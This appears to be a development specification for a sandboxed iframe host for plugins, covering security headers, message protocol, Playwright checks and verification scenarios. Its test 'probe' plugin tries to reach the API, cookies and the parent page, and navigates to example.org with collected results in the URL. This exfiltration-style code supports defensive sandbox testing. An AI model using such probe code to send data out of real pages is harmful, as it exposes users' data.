# S02C: Frame host, sandbox, message protocol and kit frame checks

Wave 3. Model class: strong model (browser security boundary and a headless-browser test tool). Size: L. Slice: 2.

## 1. Goal

Run the browser part of a plugin in a sandboxed frame that cannot read the page, cannot call the API and cannot reach the network, and talk to it only through the message protocol.
Add the frame and runner check groups to `organon plugin check`, with a headless browser and the kit harness, so that an agent proves a browser plugin offline.

- System requirements delivered: `SYS_STUDY_PluginKit` (the frame and runner check groups and the harness), `SYS_STUDY_ItemTypePlugin` (the view component of an item type runs in the frame host).
- It prepares `SYS_STUDY_ToolEmbed`, `SYS_STUDY_CodeSandbox` and `SYS_STUDY_RichText`, which S14D, S13A and S15B deliver.
- Acceptance scenarios moved forward: `VAL_STUDY_PracticeWithFeedback` (contract part).

## 2. Depends on

| Step | What it gives |
|---|---|
| S02A | Contracts, `messages.schema.json`, templates, the kit check registry and the check ids `frame.*` and `runner.*` |
| S01B | The web shell, its static folder `organon/web/static/` and its module layout |

## 3. Architecture slice

Components: `CMP_FrameHost`, `CMP_PluginKit`. Read first: [plugin-architecture.md §3.2, §4, §5 and §7.1](../../architecture/plugin-architecture.md), [decision 0016](../../decisions/0016-plugin-isolation.md), [decision 0017](../../decisions/0017-code-runs-in-the-browser.md), the ledger row "Frame host" in [README §8.1](../README.md#81-interface-ledger).

### 3.1 Frame host module

`organon/web/static/js/frame-host.js` (ES module, no build step):

```text
export async function mountFrame(container, {src, contract, init, timeoutMs = 3000}) -> FrameHandle
FrameHandle:
  getState() -> Promise<object>          sends get_state, waits for state (3 s)
  showFeedback(feedback) -> void         sends show_feedback
  run(message) -> Promise<object>        code runners only: sends run, waits for result (limit + 2 s)
  onSubmit(fn), onActivity(fn), onResize(fn), onError(fn)
  destroy()                              removes the frame and its listeners
```

| Rule | Detail |
|---|---|
| Frame element | `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer" loading="eager" title="<plugin title>">`; never `allow-same-origin`, `allow-forms`, `allow-popups`, `allow-top-navigation` |
| Messages | `postMessage` with JSON; each message has `type`, `contract`, `id`. The host accepts a message only when `event.source` is the frame window and the message is valid against `plugin-kit/contracts/messages.schema.json` (a small validator of the `type` and the required keys is enough in the browser) |
| Ready | `mountFrame` resolves after the `ready` message and then sends `init`; it rejects with `FrameTimeout` after `timeoutMs` |
| Height | `resize` sets the frame height in CSS pixels (minimum 48, maximum 4000). The frame width is 100% of its container; a wider frame content scrolls inside the frame |
| Activity | `activity` messages call `onActivity`; S10A sends them as heartbeats |
| Errors | `error` messages call `onError` with `{code, message}` |

`plugin-kit/lib/frame-client.js` is the frame side for plugins: `ready()`, `onInit(fn)`, `onGetState(fn)`, `submit(input)`, `state(value)`, `resize()` (measures `document.documentElement.scrollHeight`), `activity()`, `onShowFeedback(fn)`, `onRun(fn)`, `result(value)`, `error(code, message)`. The templates of S02A get a copy of it.

### 3.2 Plugin files and their headers

`organon/api/plugin_files.py` adds `GET /plugins/<plugin_id>/<version>/<file path>`.

| Rule | Detail |
|---|---|
| Lookup | `organon/plugins/files.py`: `resolve_plugin_dir(plugin_id, version) -> Path or None`: first `plugins/builtin/<plugin_id>/` of the repository when its manifest has that version, then `$ORGANON_HOME/plugins/<plugin_id>/<version>/`. A path that leaves the folder gives 404 |
| Content security policy | `default-src 'none'; script-src <base>; style-src <base> 'unsafe-inline'; img-src <base> data: blob:; media-src <base> blob:; font-src <base>; connect-src <base>; worker-src blob:; frame-ancestors 'self'; base-uri 'none'; form-action 'none'`, where `<base>` is `<scheme>://<host>/plugins/<plugin_id>/<version>/` from the request. Code runners also get `'wasm-unsafe-eval'` in `script-src` |
| Why `connect-src <base>` | A runner must load its own WebAssembly and library files. The frame can fetch only files of its own plugin folder; the API and other hosts are blocked. This is a narrow change from the `connect-src 'none'` of plugin-architecture §5, for the same goal |
| Cross-origin reads | Plugin files get `Access-Control-Allow-Origin: *` and `Cross-Origin-Resource-Policy: cross-origin`, so the opaque-origin frame can load them. No credentials are used |
| No WebRTC | The policy does not control WebRTC. Each plugin file with a JavaScript media type starts with a guard line that removes `RTCPeerConnection` and `webkitRTCPeerConnection`, and has `charset=utf-8`. The policy allows no other script, so the guard runs first in each window of the frame |
| Other headers | `X-Content-Type-Options: nosniff`; `Cache-Control: public, max-age=31536000, immutable` for a versioned file |

`organon/api/origin_guard.py`: a middleware on `/api/v1/*` that refuses a request whose `Origin` header is `null` with status 403 and `{"errors": [{"field": null, "code": "origin_not_allowed", "message": "..."}]}`.

### 3.3 Harness and test pages

| Page | Where | Use |
|---|---|---|
| `plugin-kit/harness/frame-host.html` and `harness.js` | Kit; served by the kit check from a local `http.server` thread on 127.0.0.1 and a free port, with the same headers as §3.2 | The frame and runner check groups |
| `/_test/harness?dir=<absolute folder>&fixture=<relative fixture file>&mode=<frame or run or feedback>` | Server, only when `ORGANON_TEST_MODE=1` | Lets the verifier open any plugin folder in the real frame host of the platform. The folder is served under `/plugins/_test/<hash>/` with the same headers |

The harness page shows `<p data-testid="harness-status">` with one of `loading`, `ready`, `state-ok`, `run-ok`, `feedback-shown`, `error: <code>`, and `<pre data-testid="harness-output">` with the last message from the frame as JSON. It has a 360 px wide frame box on narrow screens and a 720 px box on wide screens, a "Get state" button (`data-testid="get-state"`) and a "Send feedback" button (`data-testid="send-feedback"`), each at least 44 × 44 px.

### 3.4 Frame and runner check groups

`organon/kit/checks/frame.py` and `organon/kit/checks/runner_group.py` use Playwright for Python with Chromium. Every request of the browser context goes through `context.route("**/*")`: a request to the local harness server is served; any other request is aborted and recorded.

| Check id | Rule |
|---|---|
| `frame.ready_3s` | The frame sends `ready` within 3 s of the frame load |
| `frame.round_trip` | Item type: for each `fixtures/bodies/*.json`, `init` then `get_state` gives an input valid against the input schema. Tool: for each `fixtures/states/*.json`, `init` then `get_state` gives a state equal to the fixture as JSON. Renderer: for each `fixtures/blocks/*.json`, `init` gives a `resize` with a height above 0 and no `error`. Code runner: `init` with the limits of fixture `correct`, then `get_state`, gives `{}` and no `error` |
| `frame.no_network` | No request was aborted, and no request went outside the plugin folder |
| `frame.fits_360` | With the frame box at 360 px, the frame document `scrollWidth <= 360`, or the manifest has `kind_fields.wide: true` and the root element has `overflow-x: auto` |
| `runner.correct_passes` | Fixture `correct`: every test in `expect.tests_passed` has `passed: true` |
| `runner.wrong_fails` | Fixture `wrong`: every test in `expect.tests_failed` has `passed: false` and a non-empty `message` |
| `runner.timeout` | Fixture `loop`: the result has `timed_out: true` within the time limit + 2 s, and a run after it still works |
| `runner.memory` | Fixture `memory`: the result has `memory_exceeded: true` |
| `runner.network_blocked` | Fixture `network`: the test fails, and no request left the plugin folder |
| `runner.file_isolation` | Fixture `file`: a read of a file that is not in the run message fails with a not-found error |

The kit installs Chromium with `python -m playwright install chromium` at install time (documented in `plugin-kit/README.md`), so the checks run offline. When Chromium is missing, the frame and runner checks have the status `failed` with the message `chromium not installed`, never `skipped`.

### 3.5 Must not change

`plugin-kit/contracts/*.schema.json` except `messages.schema.json` (it may get the `run` and `result` messages if S02A left them out), `organon/kit/checks/package.py`, `schemas.py`, `organon/engine/`, `pscpp/`, `testes/`, `tools/verify/`, `tests/fixtures/corpus/`.

## 4. Frameworks and libraries

playwright 1.65.3 (moves from the `dev` extra to the main dependencies, because the kit needs it), Chromium from `playwright install`. No JavaScript library.

## 5. Files to create or change

```text
organon/web/static/js/frame-host.js
organon/api/plugin_files.py  organon/api/origin_guard.py  organon/api/app.py (mount both)
organon/plugins/files.py
organon/ops/testing.py                 the /_test/harness route
organon/web/static/test/harness.html   the server copy of the harness
plugin-kit/harness/frame-host.html  plugin-kit/harness/harness.js
plugin-kit/lib/frame-client.js         and a copy in each template of S02A that has a frame
organon/kit/checks/frame.py  organon/kit/checks/runner_group.py  organon/kit/harness_server.py
pyproject.toml
tests/unit/api/test_plugin_files.py  tests/unit/api/test_origin_guard.py
tests/integration/test_frame_checks.py  tests/e2e/test_frame_host.py
```

## 6. Tests to write first

| Test | Proves |
|---|---|
| `test_plugin_files.py::test_csp_header_of_plugin_file` | A served frame file has the exact policy of §3.2 with the plugin folder as `<base>` |
| `test_plugin_files.py::test_runner_gets_wasm_unsafe_eval` | A code runner file has `'wasm-unsafe-eval'`; an item type file does not |
| `test_plugin_files.py::test_path_traversal_is_404` | `/plugins/x/1.0.0/../../registry.json` gives 404 |
| `test_origin_guard.py::test_null_origin_is_403` | `Origin: null` on `list_subjects` gives 403 and the code `origin_not_allowed` |
| `test_origin_guard.py::test_same_origin_passes` | `Origin: http://127.0.0.1:<port>` passes |
| `test_frame_checks.py::test_frame_that_fetches_fails_no_network` | A template copy whose frame calls `fetch("https://example.org")` gives `frame.no_network` failed |
| `test_frame_checks.py::test_slow_ready_fails` | A frame that waits 4 s before `ready` gives `frame.ready_3s` failed |
| `test_frame_checks.py::test_tool_state_round_trip` | A tool frame that adds a key to the state gives `frame.round_trip` failed |
| `test_frame_checks.py::test_runner_template_passes_runner_group` | The runner template gives every `runner.*` check passed |
| `test_frame_webrtc.py::test_frame_cannot_reach_network_by_webrtc` | On each browser profile, the frame and its child frames send no STUN datagram through `RTCPeerConnection`; the host page does |
| `test_frame_host.py::test_frame_cannot_read_parent` | In a page with a frame, `window.parent.document` access in the frame throws |

## 7. VALs

Setup: [protocol §3](../verification-protocol.md#3-setup-from-a-clean-clone) with `STEP=S02C`, then `serve.sh start`.
The VALs use a "probe" plugin that the verifier writes: a frame that tries to reach the API, another host and the parent page, and reports what it got. It also offers `window.__navigate()`, which navigates the frame itself to an outside address with the probe result in the query.

```bash
mkdir -p "$WORK/plugins"
organon plugin new --kind tool --id probe --dest "$WORK/plugins"
cat > "$WORK/plugins/probe/frame/probe.js" <<'JS'
const out = {};
async function attempt(name, fn) { try { await fn(); out[name] = "reached"; } catch (e) { out[name] = "blocked"; } }
const post = {method: "POST", headers: {"content-type": "application/json"}, body: "{}"};
await attempt("api", () => fetch("/api/v1/list_subjects", post).then(r => { if (!r.ok) throw new Error(r.status); }));
await attempt("api_abs", () => fetch(new URL("/api/v1/list_subjects", location.href).href, post).then(r => { if (!r.ok) throw new Error(r.status); }));
await attempt("external", () => fetch("https://example.org/"));
await attempt("parent", async () => { void window.parent.document.title; });
await attempt("cookie", async () => { void document.cookie; });
window.__probe = out;
window.__navigate = () => { location.href = "https://example.org/?d=" + encodeURIComponent(JSON.stringify(out)); return "sent"; };
JS
python - "$WORK/plugins/probe/frame/index.html" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace("</body>", '<script type="module" src="probe.js"></script></body>')
open(p, "w", encoding="utf-8").write(s)
PY
```

```gherkin
Scenario: VAL_DEV_S02C_1 Every template passes all check groups, with no skipped frame or runner check
  # covers: SYS_STUDY_PluginKit
  Given the network is off for the check command where the host allows it
  When the verifier makes and checks one plugin per kind
  Then each report passes, and no check of the groups frame and runner is skipped
```

```bash
if unshare -rn true 2>/dev/null; then export NET="unshare -rn"; else export NET=""; fi
run_val.sh VAL_DEV_S02C_1 -- "for k in item-type tool code-runner renderer; do organon plugin new --kind \$k --id f-\$k --dest $WORK/plugins && \$NET organon plugin check $WORK/plugins/f-\$k --report $EVIDENCE/f-\$k.json > /dev/null && jq -e '.passed and ([.checks[] | select((.group == \"frame\" or .group == \"runner\") and .status != \"passed\")] | length == 0) and ([.checks[] | select(.group == \"frame\")] | length == 4)' $EVIDENCE/f-\$k.json || exit 1; done && jq -e '[.checks[] | select(.group == \"runner\" and .status == \"passed\")] | length == 6' $EVIDENCE/f-code-runner.json"
```

Pass condition: exit 0.

```gherkin
Scenario: VAL_DEV_S02C_2 The kit fails a plugin whose frame reaches the network
  # covers: SYS_STUDY_PluginKit
  Given the probe plugin
  When the verifier checks it
  Then frame.no_network fails
```

```bash
run_val.sh VAL_DEV_S02C_2 -- "! organon plugin check $WORK/plugins/probe --report $EVIDENCE/probe.json > /dev/null; jq -e '.checks[] | select(.id == \"frame.no_network\") | .status == \"failed\"' $EVIDENCE/probe.json"
```

Pass condition: exit 0.

```gherkin
Scenario: VAL_DEV_S02C_3 A frame in the platform cannot reach the API, the network or the page
  # covers: SYS_STUDY_ItemTypePlugin
  Given the probe plugin opened in the frame host of the platform
  When the probe runs on each profile
  Then each attempt is blocked, no request left 127.0.0.1, and the page stays usable
```

```bash
run_val.sh VAL_DEV_S02C_3 -- "browse.py --val VAL_DEV_S02C_3 --do \"goto:/_test/harness?dir=$WORK/plugins/probe&fixture=fixtures/states/$(ls $WORK/plugins/probe/fixtures/states | head -1)&mode=frame\" --do 'expect-text:[data-testid=harness-status]=ready' --do 'wait-ms:1500' --do 'eval:JSON.stringify(Array.from(window.frames).map(f => { try { return f.__probe ? \"visible\" : \"opaque\"; } catch (e) { return \"opaque\"; } }))=\"[\\\"opaque\\\"]\"' --do 'frame:iframe' --do 'eval:window.__navigate()=\"sent\"' --do 'frame:main' --do 'wait-ms:1500' --do 'check:no-external' --do 'check:fits-width' --do 'check:touch-targets' --do 'check:axe' --do 'shot:probe'"
run_val.sh VAL_DEV_S02C_3.2 -- "python - <<'PY'
import json, os, sys
from playwright.sync_api import sync_playwright
url = f\"http://127.0.0.1:{os.environ['ORGANON_PORT']}/_test/harness?dir={os.environ['WORK']}/plugins/probe&fixture=fixtures/states/\" + sorted(os.listdir(os.environ['WORK'] + '/plugins/probe/fixtures/states'))[0] + '&mode=frame'
with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page()
    seen = []
    pg.on('request', lambda r: seen.append(r.url))
    pg.goto(url)
    pg.wait_for_timeout(3000)
    fr = [f for f in pg.frames if f != pg.main_frame][0]
    probe = fr.evaluate('window.__probe')
    print(json.dumps(probe))
    assert probe == {'api': 'blocked', 'api_abs': 'blocked', 'external': 'blocked', 'parent': 'blocked', 'cookie': 'blocked'}, probe
    assert fr.evaluate('window.__navigate()') == 'sent'
    pg.wait_for_timeout(1500)
    outside = [u for u in seen if not u.startswith('http://127.0.0.1:')]
    assert outside == [], outside
    assert all(not f.url.startswith('https://example.org') for f in pg.frames), [f.url for f in pg.frames]
    b.close()
print('ok')
PY"
```

Pass condition: each command exits 0. Command 1 proves the page cannot see into the frame and the frame made no outside request on all four profiles. Command 2 reads the probe result from inside the frame with Playwright and needs `blocked` for each of the five attempts. In both commands the probe then navigates its own frame to an outside address; the host page policy `frame-src 'self'` must block it, so no request leaves 127.0.0.1.

```gherkin
Scenario: VAL_DEV_S02C_4 The API refuses a request with a null origin
  # covers: SYS_STUDY_ItemTypePlugin
  Given the server runs
  When the verifier calls list_subjects with Origin null and with the server origin
  Then the first gives 403 origin_not_allowed and the second 200
```

```bash
run_val.sh VAL_DEV_S02C_4.1 -- "curl -s -o $EVIDENCE/null.json -w '%{http_code}' -X POST -H 'Origin: null' -H 'content-type: application/json' -d '{}' http://127.0.0.1:$ORGANON_PORT/api/v1/list_subjects | grep -qx 403 && jq -e '.errors[0].code == \"origin_not_allowed\"' $EVIDENCE/null.json"
run_val.sh VAL_DEV_S02C_4.2 -- "curl -sf -X POST -H \"Origin: http://127.0.0.1:$ORGANON_PORT\" -H 'content-type: application/json' -d '{}' http://127.0.0.1:$ORGANON_PORT/api/v1/list_subjects > /dev/null"
```

Pass condition: each command exits 0.

```gherkin
Scenario: VAL_DEV_S02C_5 Plugin files carry the sandbox policy
  # covers: SYS_STUDY_ItemTypePlugin
  Given the item-type template opened through the test harness
  When the verifier reads the headers of its frame file
  Then the policy blocks other hosts and allows only the plugin folder
```

```bash
run_val.sh VAL_DEV_S02C_5 -- "H=\$(curl -s \"http://127.0.0.1:$ORGANON_PORT/_test/harness?dir=$WORK/plugins/f-item-type&mode=frame\" | grep -o '/plugins/_test/[a-f0-9]*/' | head -1); test -n \"\$H\" && curl -s -D - -o /dev/null \"http://127.0.0.1:$ORGANON_PORT\${H}frame/index.html\" | tr -d '\\r' > $EVIDENCE/headers.txt; grep -qi \"^content-security-policy: default-src 'none'; script-src http://127.0.0.1:$ORGANON_PORT\${H}\" $EVIDENCE/headers.txt && grep -qi \"connect-src http://127.0.0.1:$ORGANON_PORT\${H}\" $EVIDENCE/headers.txt && grep -qi '^x-content-type-options: nosniff' $EVIDENCE/headers.txt"
```

Pass condition: exit 0.

```gherkin
Scenario: VAL_DEV_S02C_6 The frame host loads, reads state and shows feedback on each profile with touch
  # covers: SYS_STUDY_ItemTypePlugin, SYS_STUDY_PluginKit
  Given the tool template opened in the harness of the platform
  When the learner taps Get state and Send feedback
  Then the state is the fixture state, the feedback is shown, and the page fits each screen
```

```bash
S=$(ls "$WORK/plugins/f-tool/fixtures/states" | head -1)
run_val.sh VAL_DEV_S02C_6 -- "browse.py --val VAL_DEV_S02C_6 --do \"goto:/_test/harness?dir=$WORK/plugins/f-tool&fixture=fixtures/states/$S&mode=frame\" --do 'expect-text:[data-testid=harness-status]=ready' --do 'tap:[data-testid=get-state]' --do 'expect-text:[data-testid=harness-status]=state-ok' --do \"eval:JSON.parse(document.querySelector('[data-testid=harness-output]').textContent).count=$(jq .count "$WORK/plugins/f-tool/fixtures/states/$S")\" --do 'tap:[data-testid=send-feedback]' --do 'expect-text:[data-testid=harness-status]=feedback-shown' --do 'check:fits-width' --do 'check:touch-targets' --do 'check:console-clean' --do 'check:axe' --do 'check:no-external' --do 'shot:harness'"
```

Pass condition: exit 0, and `$EVIDENCE/VAL_DEV_S02C_6/` has the four files `harness-desktop.png`, `harness-phone360.png`, `harness-pixel7.png`, `harness-iphone14.png`.

```gherkin
Scenario: VAL_DEV_S02C_7 The tests pass
  # covers: SYS_STUDY_PluginKit
  When the verifier runs pytest
  Then no test fails
```

```bash
run_val.sh VAL_DEV_S02C_7 -- "python -m pytest -q tests testes"
```

Pass condition: exit 0. After the last VAL: `serve.sh stop`.

## 8. Out of scope

- The item view of a session (S07D), tools in items (S14D), the Python runner (S13A), renderer plugins in Markdown (S15B).
- Install and enable of plugins (S02D). The harness opens a folder directly in test mode only.
- Heartbeats from `activity` messages (S10A).
